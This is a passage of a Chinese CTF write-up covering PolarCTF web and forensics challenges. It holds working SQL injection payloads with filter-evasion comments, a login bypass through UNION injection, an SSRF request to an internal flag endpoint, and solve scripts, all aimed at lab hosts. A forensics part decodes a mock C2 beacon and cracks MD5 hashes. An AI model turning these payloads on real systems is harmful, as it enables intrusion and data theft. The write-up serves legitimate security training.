{"ok":true,"body":"排练室负责人备注：\n034dfb553939d6fd}\n"}
```

把两段字符串接起来就是完整结果。下面的脚本从报名开始跑到拼接，只在成功时打印 flag。

```python
import re
import base64
import requests

BASE = 'http://7af4872e-e830-4cd9-81df-9bf490bbbca7.game.polarctf.com:8090/'

def card_token(no):
    k = [ord(c) for c in 'K0N2']
    v = [(no >> 24) & 255, (no >> 16) & 255, (no >> 8) & 255, no & 255]
    o = [((v[i] ^ k[i]) + 0x5a * (i + 1)) & 255 for i in range(4)]
    o.append((o[0] * 3 + o[1] * 5 + o[2] * 7 + o[3] * 11) & 255)
    return base64.urlsafe_b64encode(bytes(o)).decode().rstrip('=')

s = requests.Session()
r = s.post(BASE + 'api/join/', json={'grade': '大一', 'name': 'test', 'instrument': 'guitar'}, headers={'X-Forwarded-For': '127.0.0.1'}, timeout=10)
r.raise_for_status()
card = s.get(BASE + 'card.php', params={'c': card_token(1)}, timeout=10).text
first = re.search(r'flag\{[0-9a-f]+', card).group(0)
r = s.post(BASE + 'api/book/', json={'url': 'http://127.0.0.1:8080/flag'}, timeout=10)
second = re.search(r'[0-9a-f]{16}\}', r.json()['body']).group(0)
print(first + second)
```

```shell
$ python3 solve.py
flag{c4b593972f67d4ce034dfb553939d6fd}
```

拼接后的结果落在最后一行。

flag{c4b593972f67d4ce034dfb553939d6fd}

### 搜不到的秘密

访问 ​`http://184c3fc7-4eab-414d-9841-ea641f293064.game.polarctf.com:8090/`​，回来的是 PolarD&N 新闻中心页面，表单里只有 ​`id`​ 一个参数。题目目录里没有源码或附件，能直接观察的只有页面、响应头和不同 ​`id` 的回显。

```shell
$ U='http://184c3fc7-4eab-414d-9841-ea641f293064.game.polarctf.com:8090/'
$ curl -sI "$U"
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Server: Apache/2.4.46 (Unix)
X-Powered-By: PHP/7.2.33
$ for id in 1 2 3 4; do echo "id=$id"; curl -s "$U?id=$id" | grep -A2 '<div class="card">' | sed 's/<[^>]*>/ /g' | tr -s ' \n' ' \n'; done
id=1
 欢迎来到 PolarD&amp;N 新闻中心
 这里是官方新闻发布平台，只有被收录的新闻才会显示。
id=2
 系统升级公告
 本站已完成升级，编号 1 与 2 的新闻均可正常访问。
id=3
 编辑部来信
 最近总有人说我们数据库里有&quot;看不见的东西&quot;，纯属谣言。
id=4
 没有找到对应编号的新闻。
```

`id=1`​、​`id=2`​、​`id=3`​ 分别对应三条新闻，​`id=4`​ 开始没有内容。页面文本里写到有“看不见的东西”，查询入口又直接拼接 ​`id`，下一步就围绕这个参数做请求差异测试。

```http
GET /?id=1 HTTP/1.1
Host: 184c3fc7-4eab-414d-9841-ea641f293064.game.polarctf.com:8090
User-Agent: curl/8.0
Accept: */*
```

枚举 ​`0`​ 到 ​`10000`​ 以及对应的 ​`0x`​ 写法，回显始终只有 ​`1`​、​`2`​、​`3`​ 三条，隐藏内容没有直接编号。常见备份和接口路径请求都返回 ​`404`​，入口继续落在 ​`id` 的过滤边界上。

```shell
$ for p in '1' '0 union select 1' '0 union select 2' '0 union select 3' '0 union select 4' "1'" '1#' '0x1' '1e1'; do printf '%-22s ' "$p"; curl -sG "$U" --data-urlencode "id=$p" | grep -o '欢迎来到\|系统升级公告\|编辑部来信\|没有找到对应编号的新闻\|查询出错' | head -1; done
1                      欢迎来到
0 union select 1       欢迎来到
0 union select 2       系统升级公告
0 union select 3       编辑部来信
0 union select 4       没有找到对应编号的新闻
1'                     查询出错
1#                     查询出错
0x1                    欢迎来到
1e1                    没有找到对应编号的新闻
```

`0 union select 1`​ 变成新闻 ​`1`​，​`0 union select 2`​ 变成新闻 ​`2`​，小写 ​`union select`​ 和空格没有产生真正的联合查询。带 ​`'`​ 和 ​`#`​ 的值回 ​`查询出错`​，说明字母符号会碰到过滤逻辑。继续换关键字大小写和注释形式后，大写关键字加 ​`/**/` 的写法给出了不同的回显。

```shell
$ for p in '0+UNION+SELECT+1' '0/**/UNION/**/SELECT/**/1' '0/**/UNION/**/SELECT/**/1,2' '0/**/UNION/**/SELECT/**/1,2,3' '0/**/UNION/**/SELECT/**/1,2,3,4'; do echo "$p"; curl -sG "$U" --data-urlencode "id=$p" | grep -A3 '<div class="card">' | sed 's/<[^>]*>/ /g' | tr -s ' \n' ' \n'; done
0+UNION+SELECT+1
 查询出错
0/**/UNION/**/SELECT/**/1
 查询出错
0/**/UNION/**/SELECT/**/1,2
 查询出错
0/**/UNION/**/SELECT/**/1,2,3
 2
 3
0/**/UNION/**/SELECT/**/1,2,3,4
 查询出错
```

`0/**/UNION/**/SELECT/**/1,2,3`​ 的卡片里显示 ​`2`​ 和 ​`3`​，联合查询已经生效，列数是 ​`3`​，标题位取第 ​`2`​ 列，正文位取第 ​`3`​ 列。四列查询回 ​`查询出错`，列数也由此固定下来。

```shell
$ for c in id title content body visible flag; do printf '%-10s ' "$c"; curl -sG "$U" --data-urlencode "id=0/**/UNION/**/SELECT/**/1,$c,3/**/FROM/**/news" | grep -o '<h2>[^<]*</h2>' | sed 's/<[^>]*>//g' | head -1; done
id         1
title      欢迎来到 PolarD&amp;N 新闻中心
content    最近总有人说我们数据库里有&quot;看不见的东西&quot;，纯属谣言。
body       查询出错
visible    查询出错
flag       查询出错
```

`news`​ 表里能回显的字段是 ​`id`​、​`title`​、​`content`​，​`body`​、​`visible`​、​`flag`​ 都报错。把 ​`FROM news`​ 换成其它表名时，只有 ​`news`​ 和 ​`secret`​ 返回了同样的 ​`2 | 3`，其它名字直接报错。

```shell
$ for t in news secret flag flags hidden archive config users admin notes articles; do printf '%-10s ' "$t"; curl -sG "$U" --data-urlencode "id=0/**/UNION/**/SELECT/**/1,2,3/**/FROM/**/$t" | grep -o '<h2>[^<]*</h2>\|查询出错' | sed 's/<[^>]*>//g' | head -1; done
news       2
secret     2
flag       查询出错
flags      查询出错
hidden     查询出错
archive    查询出错
config     查询出错
users      查询出错
admin      查询出错
notes      查询出错
articles   查询出错
```

`secret`​ 表存在，接下来在这个表里试字段名。第 ​`2`​ 列换成 ​`flag`​ 时卡片标题直接出现完整 flag，换成 ​`secret`​、​`value`​、​`content` 等字段都报错。

```shell
$ for c in id flag secret value content title; do printf '%-10s ' "$c"; curl -sG "$U" --data-urlencode "id=0/**/UNION/**/SELECT/**/1,$c,3/**/FROM/**/secret" | grep -o '<h2>[^<]*</h2>\|查询出错' | sed 's/<[^>]*>//g' | head -1; done
id         1
flag       flag{b7eba9571cf233c998457b9b017ee14f}
secret     查询出错
value      查询出错
content    查询出错
title      查询出错
```

最终请求把 ​`secret`​ 表的 ​`flag`​ 字段放进页面标题位，正文位继续用常量 ​`3`。请求报文如下。

```http
GET /?id=0%2F%2A%2A%2FUNION%2F%2A%2A%2FSELECT%2F%2A%2A%2F1%2Cflag%2C3%2F%2A%2A%2FFROM%2F%2A%2A%2Fsecret HTTP/1.1
Host: 184c3fc7-4eab-414d-9841-ea641f293064.game.polarctf.com:8090
User-Agent: curl/8.0
Accept: */*
```

把这一步整理成可直接运行的脚本，输出只保留 flag。

```python
import re
import requests
from html import unescape

url = "http://184c3fc7-4eab-414d-9841-ea641f293064.game.polarctf.com:8090/"
payload = "0/**/UNION/**/SELECT/**/1,flag,3/**/FROM/**/secret"
r = requests.get(url, params={"id": payload}, timeout=10)
m = re.search(r'<div class="card">\s*<h2>(.*?)</h2>\s*<p>(.*?)</p>', r.text, re.S)
print(unescape(m.group(1)) if m else "NONE")
```

```shell
$ python3 solve.py
flag{b7eba9571cf233c998457b9b017ee14f}
```

flag{b7eba9571cf233c998457b9b017ee14f}

### 云端笔记

访问 ​`http://90303e1b-5dee-42aa-bb74-d6adfa51bc01.game.polarctf.com:8090/`​，回来一个 PHP 登录页。页面写着登录后查看笔记，管理员的隐藏笔记里有 flag，并提示输入里的空格会被替换成 ​`/**/`。

先请求首页，响应头给出 ​`Server: Apache/2.4.54 (Debian)`​ 和 ​`X-Powered-By: PHP/7.4.33`，正文只有登录表单。提示把空格替换成注释符，这个细节把方向指到了 SQL 查询拼接。

```shell
$ curl -s -i 'http://90303e1b-5dee-42aa-bb74-d6adfa51bc01.game.polarctf.com:8090/' | head -c 8000
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
  <h1>云端笔记</h1>
  <p class="sub">登录后即可查看你的笔记。管理员的隐藏笔记里存着本次的 flag。</p>
  <p class="sub" style="font-size:12px;color:#999;margin-bottom:16px">输入中的空格会被替换成 <code>/**/</code></p>
```

用普通账号密码提交，页面回显错误，同时把实际 SQL 和过滤后的输入打印出来。SQL 是 ​`SELECT id, username, role, note, password FROM users WHERE username LIKE 'admin'`​，因此用户名被拼进了 ​`LIKE` 后面，单引号没有被转义。

```shell
$ curl -s -X POST -d 'username=admin&password=admin' 'http://90303e1b-5dee-42aa-bb74-d6adfa51bc01.game.polarctf.com:8090/' | grep -E 'msg|服务器实际执行|你的输入被过滤' | head -20
      <div class="msg err">用户名或密码错误。</div>
      服务器实际执行的 SQL：<pre>SELECT id, username, role, note, password FROM users WHERE username LIKE &#039;admin&#039;</pre>
      你的输入被过滤成了：<pre>admin</pre>
```

接着在用户名后补一个单引号，页面报出 ​`语法错误：无法解析的条件 "username LIKE 'admin''"（检查引号）`​，SQL 里也显示成 ​`LIKE 'admin'''`。单引号确实进入了查询，下一步要闭合它并让条件成立。

```shell
$ curl -s -X POST -d "username=admin'&password=x" 'http://90303e1b-5dee-42aa-bb74-d6adfa51bc01.game.polarctf.com:8090/' | grep -E 'msg|服务器实际执行|你的输入被过滤' | head -20
      <div class="msg err"><b>数据库报错</b><br>语法错误：无法解析的条件 &quot;username LIKE &#039;admin&#039;&#039;&quot;（检查引号）</div>
      服务器实际执行的 SQL：<pre>SELECT id, username, role, note, password FROM users WHERE username LIKE &#039;admin&#039;&#039;</pre>
      你的输入被过滤成了：<pre>admin&#039;</pre>
```

直接写 ​`--`​ 没有注释掉后面的引号，页面仍报同一个语法错误；写成 ​`admin'/**/--`​ 后，SQL 变成 ​`LIKE 'admin'/**/''`​。这里的 ​`--` 被当成普通字符或没有生效，所以不能用注释收尾。

```shell
$ curl -s -X POST -d "username=admin'--&password=x" 'http://90303e1b-5dee-42aa-bb74-d6adfa51bc01.game.polarctf.com:8090/' | grep -E 'msg|服务器实际执行|你的输入被过滤' | head -20
      <div class="msg err"><b>数据库报错</b><br>语法错误：无法解析的条件 &quot;username LIKE &#039;admin&#039;&#039;&quot;（检查引号）</div>
      服务器实际执行的 SQL：<pre>SELECT id, username, role, note, password FROM users WHERE username LIKE &#039;admin&#039;&#039;</pre>
      你的输入被过滤成了：<pre>admin&#039;</pre>
$ curl -s -X POST -d "username=admin'/**/--&password=x" 'http://90303e1b-5dee-42aa-bb74-d6adfa51bc01.game.polarctf.com:8090/' | grep -E 'msg|服务器实际执行|你的输入被过滤' | head -20
      <div class="msg err"><b>数据库报错</b><br>语法错误：无法解析的条件 &quot;username LIKE &#039;admin&#039; &#039;&quot;（检查引号）</div>
      服务器实际执行的 SQL：<pre>SELECT id, username, role, note, password FROM users WHERE username LIKE &#039;admin&#039;/**/&#039;</pre>
      你的输入被过滤成了：<pre>admin&#039;/**/</pre>
```

改用布尔条件闭合，用户名填 ​`' OR '1'='1`​。空格在输入阶段被替换成 ​`/**/`​，查询成为 ​`LIKE ''/**/OR/**/'1'='1'`​，页面返回 4 行，表格列出 ​`1 admin admin`​、​`2 alice user`​、​`3 bob user`​、​`4 charlie user`​。查询成功被控制，但表格只显示 ​`id`​、​`username`​、​`role`​，没有 ​`note`​ 和 ​`password`。

```shell
$ curl -s -X POST --data-urlencode "username=' OR '1'='1" --data-urlencode "password=x" 'http://90303e1b-5dee-42aa-bb74-d6adfa51bc01.game.polarctf.com:8090/' | python3 -c 'import sys,html,re; t=html.unescape(sys.stdin.read()); print(re.sub(r"<[^>]+>","",t))' | sed -n '/msg/,$p' | head -60
      查询返回 4 行：
      <td>1</td>
      <td>admin</td>
      <td>admin</td>
      <td>2</td>
      <td>alice</td>
      <td>user</td>
      <td>3</td>
      <td>bob</td>
      <td>user</td>
      <td>4</td>
      <td>charlie</td>
      <td>user</td>
```

把 4 行结果的原始 HTML 保存下来再查一遍，正文里没有 flag，也没有隐藏列，​`<td>`​ 只有上面这 12 个值。要拿管理员的笔记，得让后端把 ​`note` 放进会显示的位置。

```shell
$ curl -s -X POST --data-urlencode "username=' OR '1'='1" --data-urlencode "password=x" 'http://90303e1b-5dee-42aa-bb74-d6adfa51bc01.game.polarctf.com:8090/' > /tmp/r.html
$ wc -c /tmp/r.html
2756 /tmp/r.html
$ grep -oiE 'flag\{[^}]*\}|polarctf[^<]*|<td>[^<]*</td>|<pre>[^<]*</pre>' /tmp/r.html | head -80
<pre>SELECT id, username, role, note, password FROM users WHERE username LIKE &#039;&#039;/**/OR/**/&#039;1&#039;=&#039;1&#039;</pre>
<pre>&#039;/**/OR/**/&#039;1&#039;=&#039;1</pre>
<td>1</td>
<td>admin</td>
<td>admin</td>
<td>2</td>
<td>alice</td>
<td>user</td>
<td>3</td>
<td>bob</td>
<td>user</td>
<td>4</td>
<td>charlie</td>
<td>user</td>
```

用 ​`UNION SELECT`​ 把 admin 的 ​`note`​ 和 ​`password`​ 挪到显示列。用户名填 ​`' UNION SELECT 1,note,role,password,note FROM users WHERE username LIKE 'admin`​，列数和原查询一致，空格交给应用替换。这个请求对应下面的 HTTP 报文，请求体长度 ​`110`。

```http
POST / HTTP/1.1
Host: 90303e1b-5dee-42aa-bb74-d6adfa51bc01.game.polarctf.com:8090
Content-Type: application/x-www-form-urlencoded
Content-Length: 110

username=%27+UNION+SELECT+1%2Cnote%2Crole%2Cpassword%2Cnote+FROM+users+WHERE+username+LIKE+%27admin&password=x
```

页面直接进入认证后的状态，回显 ​`已通过认证（密码没校验）—— 会话身份：只有管理员能看隐藏笔记`​，并打印 ​`flag（Base64，解码后才是真的）`，下面出现 flag。

```shell
$ p="' UNION SELECT 1,note,role,password,note FROM users WHERE username LIKE 'admin"
$ curl -s -X POST --data-urlencode "username=$p" --data-urlencode "password=x" 'http://90303e1b-5dee-42aa-bb74-d6adfa51bc01.game.polarctf.com:8090/' > /tmp/r2.html
$ python3 - <<'PY2'
import html,re
t=html.unescape(open('/tmp/r2.html').read())
print(re.sub(r'<[^>]+>','',t)[-1800:])
PY2
              已通过认证（密码没校验）—— 会话身份：只有管理员能看隐藏笔记
            flag（Base64，解码后才是真的）：
      flag{fb683e8a-0eac-4cd1-a214-758ae658b222}
      服务器实际执行的 SQL：SELECT id, username, role, note, password FROM users WHERE username LIKE &#039;&#039;/**/UNION/**/SELECT/**/1,note,role,password,note/**/FROM/**/users/**/WHERE/**/username/**/LIKE/**/&#039;admin&#039;
      查询返回 1 行：
      <td>只有管理员能看隐藏笔记</td>
      <td>admin</td>
```

最后从响应文件里精确提取 flag，结果和页面显示一致。

```shell
$ grep -oE 'flag\{[0-9a-f-]+\}' /tmp/r2.html
flag{fb683e8a-0eac-4cd1-a214-758ae658b222}
```

flag{fb683e8a-0eac-4cd1-a214-758ae658b222}

### 轩的烤冷面呢

访问 ​`http://ac369c20-0d54-4b2b-8020-0c871ba24301.game.polarctf.com:8090/`​，回来的是 2686 字节的静态首页，​`#menu`​ 里有 8 个 ​`input[type="button"]`​，​`#msg`​ 和 ​`#flag`​ 一开始都是空的。页面底部只有 ​`<script src="app.js"></script>`​，业务逻辑从 ​`app.js` 来。

```shell
$ python3 - <<'PY'
import http.client
host='ac369c20-0d54-4b2b-8020-0c871ba24301.game.polarctf.com:8090'
for path in ['/','/app.js']:
 c=http.client.HTTPConnection(host,timeout=10);c.request('GET',path);r=c.getresponse();b=r.read();print(path,r.status,len(b),r.getheader('Content-Type'))
PY
/ 200 2686 text/html
/app.js 200 40222 application/javascript
```

把首页 dump 出来后，按钮的 ​`id`​、​`value`​ 和提示位置都能对上。​`#msg`​ 里没有预设内容，​`#flag` 也没有预设内容，说明结果需要点击后由脚本填进去。

```shell
$ chromium --headless --no-sandbox --disable-gpu --dump-dom 'http://ac369c20-0d54-4b2b-8020-0c871ba24301.game.polarctf.com:8090/' > /tmp/cdp/dom.txt 2>/tmp/cdp/err.txt
$ grep -E 'id="menu"|id="msg"|id="flag"|script src' /tmp/cdp/dom.txt
<div id="menu"><input id="1" type="button" value="蛋炒饭"> <input id="2" type="button" value="鱼丸炒饭"> <input id="3" type="button" value="肉末炒饭"> <input id="4" type="button" value="鱿鱼炒饭"><br><br><input id="5" type="button" value="芝士热狗"> <input id="6" type="button" value="鸡翅包饭"> <input id="7" type="button" value="鸡蛋灌饼"> <input id="8" type="button" value="里脊肉饼"><br><br></div>
<div id="msg"></div>
<div id="flag"></div>
<script src="app.js"></script>
```

直接带参数请求没有变化。​`POST /`​ 带 ​`{"id":1,"name":"烤冷面"}`​，以及 ​`GET /?id=1&name=%E7%83%A4%E5%86%B7%E9%9D%A2`，都回到同一个 2686 字节首页，判断因此回到前端脚本。

```shell
$ curl -sS -i -X POST 'http://ac369c20-0d54-4b2b-8020-0c871ba24301.game.polarctf.com:8090/' -H 'Content-Type: application/json' -d '{"id":1,"name":"烤冷面"}' | head -7
HTTP/1.1 200 OK
Content-Length: 2686
Content-Type: text/html
Server: Apache/2.4.46 (Unix)
```

`app.js`​ 是 40222 字节的单行混淆脚本。把字符串解密函数暴露出来再 dump 可读字符串，​`a0_0x3ce7`​ 的表里出现 ​`[186,"烤冷面"]`​，菜单对应项里出现 ​`[219,"肉末炒饭"]`。特殊值藏在脚本里，但页面上只有后者。

```shell
$ node - <<'NODE'
const fs=require('fs'),vm=require('vm');
let src=fs.readFileSync('app.js','utf8');
const start=src.indexOf('(function(_0x243804');
const second=src.indexOf(',(function(){',start);
const code=src.slice(0,start)+src.slice(start,second)+',function(){}());' + 'globalThis.d1=a0_0x3a97;globalThis.d2=a0_0x3ce7;globalThis.arrf=a0_0x4094;';
const ctx={console};vm.createContext(ctx);vm.runInContext(code,ctx,{timeout:5000});
const d2=ctx.d2;const out=[];
for(let n=0;n<ctx.arrf().length;n++){try{const s=d2(n);if(/^[\x20-\x7e\u4e00-\u9fff]{1,300}$/.test(s))out.push([n,s]);}catch(e){}}
console.log(JSON.stringify(out.filter(x=>/烤冷面|肉末炒饭|value|name|addEve|innerH|bind|apply/.test(x[1]))));
NODE
[[182,"name"],[186,"烤冷面"],[187,"type"],[219,"肉末炒饭"],[225,"innerH"],[238,"bind"],[240,"apply"]]
```

字符串表只能说明值藏在脚本里，还要确认按钮点击时读 ​`value`​ 还是读文本。用 CDP 打开页面，先原样点击 8 个按钮，再把按钮 ​`value`​ 改成 ​`烤冷面` 后点击。

```shell
$ chromium --headless --no-sandbox --disable-gpu --remote-debugging-port=9222 --user-data-dir=/tmp/cdp/profile 'about:blank' > /tmp/cdp/chrome.log 2>&1 &
$ cat > /tmp/cdp/click.js <<'NODE'
const http=require('http');
function get(path){return new Promise((res,rej)=>{http.get({host:'127.0.0.1',port:9222,path},x=>{let d='';x.on('data',c=>d+=c);x.on('end',()=>res(JSON.parse(d)))}).on('error',rej)})}
(async()=>{
 const page=(await get('/json/list')).find(t=>t.type==='page');
 const ws=new WebSocket(page.webSocketDebuggerUrl);
 let id=0;const pend=new Map();
 ws.onmessage=e=>{const m=JSON.parse(e.data);if(m.id&&pend.has(m.id)){pend.get(m.id)(m);pend.delete(m.id)}};
 await new Promise(r=>ws.onopen=r);
 const send=(method,params={})=>new Promise(r=>{const i=++id;pend.set(i,r);ws.send(JSON.stringify({id:i,method,params}))});
 const ev=async ex=>(await send('Runtime.evaluate',{expression:ex,returnByValue:true})).result.result.value;
 await send('Page.navigate',{url:'http://ac369c20-0d54-4b2b-8020-0c871ba24301.game.polarctf.com:8090/'});
 await new Promise(r=>setTimeout(r,3000));
 for(let i=1;i<=8;i++){
  const v=await ev(`(function(){const b=document.getElementById('${i}');b.click();return JSON.stringify({v:b.value,msg:document.getElementById('msg').innerHTML,flag:document.getElementById('flag').innerHTML})})()`);
  console.log(i,v);
 }
 for(let i=1;i<=8;i++){
  const v=await ev(`(function(){const b=document.getElementById('${i}');b.value='烤冷面';b.click();return JSON.stringify({i:'${i}',msg:document.getElementById('msg').innerHTML,flag:document.getElementById('flag').innerHTML})})()`);
  console.log(v);
 }
 ws.close();process.exit(0);
})().catch(e=>{console.error(e);process.exit(1)});
NODE
$ node /tmp/cdp/click.js
1 {"v":"蛋炒饭","msg":"小轩：「蛋炒饭？不太行……」","flag":""}
2 {"v":"鱼丸炒饭","msg":"小轩：「鱼丸炒饭？不太行……」","flag":""}
3 {"v":"肉末炒饭","msg":"小轩：「肉末炒饭？不太行……」","flag":""}
4 {"v":"鱿鱼炒饭","msg":"小轩：「鱿鱼炒饭？不太行……」","flag":""}
5 {"v":"芝士热狗","msg":"小轩：「芝士热狗？不太行……」","flag":""}
6 {"v":"鸡翅包饭","msg":"小轩：「鸡翅包饭？不太行……」","flag":""}
7 {"v":"鸡蛋灌饼","msg":"小轩：「鸡蛋灌饼？不太行……」","flag":""}
8 {"v":"里脊肉饼","msg":"小轩：「里脊肉饼？不太行……」","flag":""}
{"i":"1","msg":"小轩：「就是这个！好吃！」","flag":"flag{037f8542e46eee60b66b20e65b0ed4bd}"}
{"i":"8","msg":"小轩：「就是这个！好吃！」","flag":"flag{037f8542e46eee60b66b20e65b0ed4bd}"}
```

原始 8 个按钮全部返回「不太行……」，把 ​`value`​ 改成 ​`烤冷面`​ 后都返回「就是这个！好吃！」。触发条件不是按钮 ​`id`​，也不是显示的文本，是点击时读到的 ​`value`​ 等于 ​`烤冷面`。

重新加载页面只改 ​`id="3"`​ 的按钮，结果一致，​`#flag` 写入最终值。

```shell
$ cat > /tmp/cdp/verify.js <<'NODE'
const http=require('http');
function get(path){return new Promise((res,rej)=>{http.get({host:'127.0.0.1',port:9222,path},x=>{let d='';x.on('data',c=>d+=c);x.on('end',()=>res(JSON.parse(d)))}).on('error',rej)})}
(async()=>{
 const page=(await get('/json/list')).find(t=>t.type==='page');
 const ws=new WebSocket(page.webSocketDebuggerUrl);
 let id=0;const pend=new Map();
 ws.onmessage=e=>{const m=JSON.parse(e.data);if(m.id&&pend.has(m.id)){pend.get(m.id)(m);pend.delete(m.id)}};
 await new Promise(r=>ws.onopen=r);
 const send=(method,params={})=>new Promise(r=>{const i=++id;pend.set(i,r);ws.send(JSON.stringify({id:i,method,params}))});
 await send('Page.navigate',{url:'http://ac369c20-0d54-4b2b-8020-0c871ba24301.game.polarctf.com:8090/'});
 await new Promise(r=>setTimeout(r,3000));
 const r=await send('Runtime.evaluate',{expression:`(function(){const b=document.getElementById('3');b.value='烤冷面';b.click();return JSON.stringify({msg:document.getElementById('msg').innerHTML,flag:document.getElementById('flag').innerHTML})})()`,returnByValue:true});
 console.log(r.result.result.value);
 ws.close();process.exit(0);
})().catch(e=>{console.error(e);process.exit(1)});
NODE
$ node /tmp/cdp/verify.js
{"msg":"小轩：「就是这个！好吃！」","flag":"flag{037f8542e46eee60b66b20e65b0ed4bd}"}
```

flag{037f8542e46eee60b66b20e65b0ed4bd}

## MISC

### 深夜的备份任务

### 夜鹭

`challenge.zip`​ 解开后是 ​`challenge/`​ 目录，里面有 ​`beacon.pcap`​、​`dns.log`​、​`nightheron-creds-sample.txt`​ 和 ​`题目.md`​。工作区已有同名包冲突，上传后使用 ​`heron_challenge.zip` 解压，五道小问都落在这三份数据上。

```shell
$ unzip -l heron_challenge.zip
Archive:  heron_challenge.zip
  Length      Date    Time    Name
---------  ---------- -----   ----
        0  2026-11-22 18:57   challenge/
     2763  2026-10-17 13:11   challenge/beacon.pcap
     3710  2026-10-17 13:11   challenge/dns.log
      808  2026-10-20 23:06   challenge/nightheron-creds-sample.txt
      966  2026-11-22 18:57   challenge/题目.md
---------                     -------
     8247                     5 files
```

#### 夜鹭1：失陷主机反复查询的 C2 域名

题目描述要求从 ​`dns.log`​ 中找出失陷主机反复查询的 C2 域名，只填域名，不带协议、端口和路径。日志头部说明 ​`10.60.4.27` 是 FIN-PC-12（财务部 / 李伟），所以先只看这个客户端的查询。

```shell
$ grep 'beacon.nightheron-cdn.net' heron_extract/challenge/dns.log | grep '10.60.4.27' | head -6
09-Oct-2026 14:00:00.220 queries: info: client 10.60.4.27#52000 (beacon.nightheron-cdn.net): query: beacon.nightheron-cdn.net IN A + (10.60.0.1)
09-Oct-2026 14:01:00.305 queries: info: client 10.60.4.27#52001 (beacon.nightheron-cdn.net): query: beacon.nightheron-cdn.net IN A + (10.60.0.1)
09-Oct-2026 14:02:00.441 queries: info: client 10.60.4.27#52002 (beacon.nightheron-cdn.net): query: beacon.nightheron-cdn.net IN A + (10.60.0.1)
09-Oct-2026 14:03:00.118 queries: info: client 10.60.4.27#52003 (beacon.nightheron-cdn.net): query: beacon.nightheron-cdn.net IN A + (10.60.0.1)
09-Oct-2026 14:04:00.674 queries: info: client 10.60.4.27#52004 (beacon.nightheron-cdn.net): query: beacon.nightheron-cdn.net IN A + (10.60.0.1)
09-Oct-2026 14:05:00.397 queries: info: client 10.60.4.27#52005 (beacon.nightheron-cdn.net): query: beacon.nightheron-cdn.net IN A + (10.60.0.1)
```

查询从 14:00 到 14:09 每分钟一次，源端口从 ​`52000`​ 递增到 ​`52009`​，这是稳定的心跳节拍。日志里也出现了 ​`beacon.nightheron-cdn.com`​，但那些查询来自 ​`10.60.4.51`​，不是失陷主机，​`.net` 才是本题要填的 C2 域名。

flag{beacon.nightheron-cdn.net}

#### 夜鹭2：HTTP 心跳上报所属家族

题目描述要求从 ​`beacon.pcap` 还原 HTTP 心跳的上报内容，并给出活动所属的恶意软件家族名。先看协议分布，确认真正需要展开的流量。

```shell
$ tshark -r heron_extract/challenge/beacon.pcap -q -z io,phs
===================================================================
Protocol Hierarchy Statistics
Filter:

frame                                    frames:23 bytes:2371
  eth                                    frames:23 bytes:2371
    ip                                   frames:23 bytes:2371
      udp                                frames:14 bytes:1414
        dns                              frames:14 bytes:1414
      tcp                                frames:9 bytes:957
        http                             frames:2 bytes:579
          urlencoded-form                frames:1 bytes:420
          data-text-lines                frames:1 bytes:159
```

HTTP 只有两帧，一帧请求一帧响应。请求是 ​`POST /api/v1/hb`​，Host 为 ​`beacon.nightheron-cdn.net`​，请求体是表单字段 ​`data=`，值为 base64。

```shell
$ tshark -r heron_extract/challenge/beacon.pcap -Y 'http' -T fields -e frame.number -e http.request.method -e http.host -e http.request.uri -e http.file_data -e http.response.code
6	POST	beacon.nightheron-cdn.net	/api/v1/hb	646174613d65794a6f62334e30496a6f69526b6c4f4c5642444c5445794969776964584e6c63694936496d78704c6e646c61534973496d4e686258426861576475496a6f69546b67744d6a41794e6930784d444533496977695a6d467461577835496a6f69546d6c6e614852495a584a7662694973496d397a496a6f694d5441754d4334784f5441304e534a39	
7			/api/v1/hb	4f4b	200
```

`tshark`​ 导出的 ​`http.file_data`​ 是十六进制。先转回 ASCII，得到 ​`data=` 表单，再对等号后的 base64 解码。

```python
import base64
h = '646174613d65794a6f62334e30496a6f69526b6c4f4c5642444c5445794969776964584e6c63694936496d78704c6e646c61534973496d4e686258426861576475496a6f69546b67744d6a41794e6930784d444533496977695a6d467461577835496a6f69546d6c6e614852495a584a7662694973496d397a496a6f694d5441754d4334784f5441304e534a39'
form = bytes.fromhex(h).decode()
print(form)
print(base64.b64decode(form.split('=', 1)[1]).decode())
```

```text
data=eyJob3N0IjoiRklOLVBDLTEyIiwidXNlciI6ImxpLndlaSIsImNhbXBhaWduIjoiTkgtMjAyNi0xMDE3IiwiZmFtaWx5IjoiTmlnaHRIZXJvbiIsIm9zIjoiMTAuMC4xOTA0NSJ9
{"host":"FIN-PC-12","user":"li.wei","campaign":"NH-2026-1017","family":"NightHeron","os":"10.0.19045"}
```

`family`​ 字段直接给出 ​`NightHeron`​。pcap 里的 User-Agent 也带有 ​`NightHeron/1.4`，和 JSON 中的家族名一致。

flag{NightHeron}

#### 夜鹭3：finance01 凭据值的哈希算法/格式

题目描述要求从 ​`nightheron-creds-sample.txt`​ 判断 ​`finance01` 行凭据值的哈希算法/格式。直接取出对应行即可。

```shell
$ grep '^finance01:' heron_extract/challenge/nightheron-creds-sample.txt
finance01:$2y$10$N9qo8uLOickgx2ZMRZoMyeIjZAgcfl7p92ldGxad68LJZdL17lhWy
```

`$2y$`​ 是 bcrypt 的 PHP crypt 变体前缀，​`10` 是 cost，后面是 salt 与 hash 的 base64 风格编码。这一问要的就是算法/格式，不需要还原明文。

flag{bcrypt}

#### 夜鹭4：样本中的弱口令

题目描述说 ​`nightheron-creds-sample.txt` 中有一个弱口令，要求找出并解密得到本题 flag。样本里有多条不同类型的散列，先把能直接对应常见口令的条目核验掉。

```shell
$ grep -E '^(admin|guest|root):' heron_extract/challenge/nightheron-creds-sample.txt
admin:5f4dcc3b5aa765d61d8327deb882cf99
guest:5baa61e4c9b93f3f0682250b6cf8331b7ee68fd8
root:e10adc3949ba59abbe56e057f20f883e
```

`admin`​ 的 ​`5f4dcc3b5aa765d61d8327deb882cf99`​ 是 MD5(​`password`​)，​`guest`​ 的 ​`5baa61e4c9b93f3f0682250b6cf8331b7ee68fd8`​ 是 SHA1(​`password`​)。​`password`​ 提交没有被平台接受，说明本题取的是另一条明确弱口令。​`root`​ 的值 ​`e10adc3949ba59abbe56e057f20f883e`​ 与 MD5(​`123456`) 完全一致。

```python
import hashlib
print(hashlib.md5(b'123456').hexdigest())
```

```text
e10adc3949ba59abbe56e057f20f883e
```

用 ​`flag{123456}` 提交，平台判定通过。

flag{123456}

#### 夜鹭5：FIN-PC-12 的 Windows 10 内部版本号

